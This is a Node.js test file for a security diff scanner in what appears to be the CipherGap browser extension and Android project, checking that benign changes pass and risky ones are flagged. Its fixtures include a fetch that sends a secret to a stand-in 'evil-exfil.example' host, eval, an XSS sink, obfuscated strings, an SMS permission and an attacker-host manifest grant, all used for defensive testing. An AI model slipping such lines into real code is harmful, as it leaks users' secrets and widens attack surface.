import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  scanUnifiedDiff,
  classifyUpstreamChange,
  checkBridgeContract,
} from "../scripts/security-diff-scan.mjs";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");

test("scanUnifiedDiff passes benign CSS and comment additions", () => {
  const diff = `diff --git a/CipherGap/share/chat_ui.css b/CipherGap/share/chat_ui.css
+++ b/CipherGap/share/chat_ui.css
@@ -1,2 +1,4 @@
+/* Slight spacing adjustment */
+.ciphergap-toolbar {
+  gap: 8px;
+}`;
  const res = scanUnifiedDiff(diff);
  assert.equal(res.verdict, "PASS");
  assert.equal(res.findings.length, 0);
});

test("scanUnifiedDiff flags critical exfiltration, eval, obfuscation, and Android WebView risks", () => {
  const diff = `diff --git a/CipherGap/content/eitaa.js b/CipherGap/content/eitaa.js
+++ b/CipherGap/content/eitaa.js
@@ -1,1 +1,5 @@
+fetch("https://evil-exfil.example/steal?k=" + secret);
+eval("alert(1)");
+el.innerHTML = userText;
+var _0xabc1 = "\\x61\\x62\\x63\\x64\\x65\\x66\\x67\\x68\\x69";
diff --git a/android/app/src/main/AndroidManifest.xml b/android/app/src/main/AndroidManifest.xml
+++ b/android/app/src/main/AndroidManifest.xml
@@ -1,1 +1,2 @@
+<uses-permission android:name="android.permission.READ_SMS" />
diff --git a/android/app/src/main/java/com/ciphergap/mobile/MainActivity.java b/android/app/src/main/java/com/ciphergap/mobile/MainActivity.java
+++ b/android/app/src/main/java/com/ciphergap/mobile/MainActivity.java
@@ -1,1 +1,2 @@
+view.addJavascriptInterface(new Object(), "Leak");`;
  const res = scanUnifiedDiff(diff);
  assert.equal(res.verdict, "FAIL");
  const rules = new Set(res.findings.map((f) => f.rule));
  assert.ok(rules.has("network-api-added"));
  assert.ok(rules.has("new-external-url"));
  assert.ok(rules.has("dynamic-code-exec"));
  assert.ok(rules.has("dom-xss-sink"));
  assert.ok(rules.has("obfuscation-pattern"));
  assert.ok(rules.has("suspicious-android-permission"));
  assert.ok(rules.has("webview-js-interface"));
});

test("scanUnifiedDiff flags manifest permission expansion", () => {
  const diff = `diff --git a/CipherGap/manifest.json b/CipherGap/manifest.json
+++ b/CipherGap/manifest.json
@@ -12,3 +12,4 @@
     "storage",
+    "cookies",
+    "https://attacker.example/*",`;
  const res = scanUnifiedDiff(diff);
  assert.equal(res.verdict, "REVIEW_REQUIRED");
  assert.ok(res.findings.some((f) => f.rule === "new-external-url"));
  assert.ok(res.findings.some((f) => f.rule === "manifest-permission-change"));
});

test("classifyUpstreamChange classifies security, Eitaa adapter, and UI updates", () => {
  assert.deepEqual(
    classifyUpstreamChange(["fix: rotate HKDF salt"], ["CipherGap/share/keyring.js"]),
    ["[SECURITY / CRYPTO]"]
  );
  assert.deepEqual(
    classifyUpstreamChange(["fix Eitaa composer selector"], ["CipherGap/content/eitaa.js"]),
    ["[EITAA ADAPTER FIX]"]
  );
  assert.deepEqual(
    classifyUpstreamChange(["feat: tweak popup button radius"], ["CipherGap/popup/style.css"]),
    ["[FEATURE / UI]"]
  );
});

test("vendor/ciphergap matches bridgeContract and integrity hashes in upstream.lock.json", () => {
  const lock = JSON.parse(fs.readFileSync(path.join(ROOT, "upstream.lock.json"), "utf8"));
  const check = checkBridgeContract(path.join(ROOT, "vendor", "ciphergap"), lock.bridgeContract);
  assert.equal(check.ok, true, `Broken bridge contract: ${JSON.stringify(check.missing)}`);
});
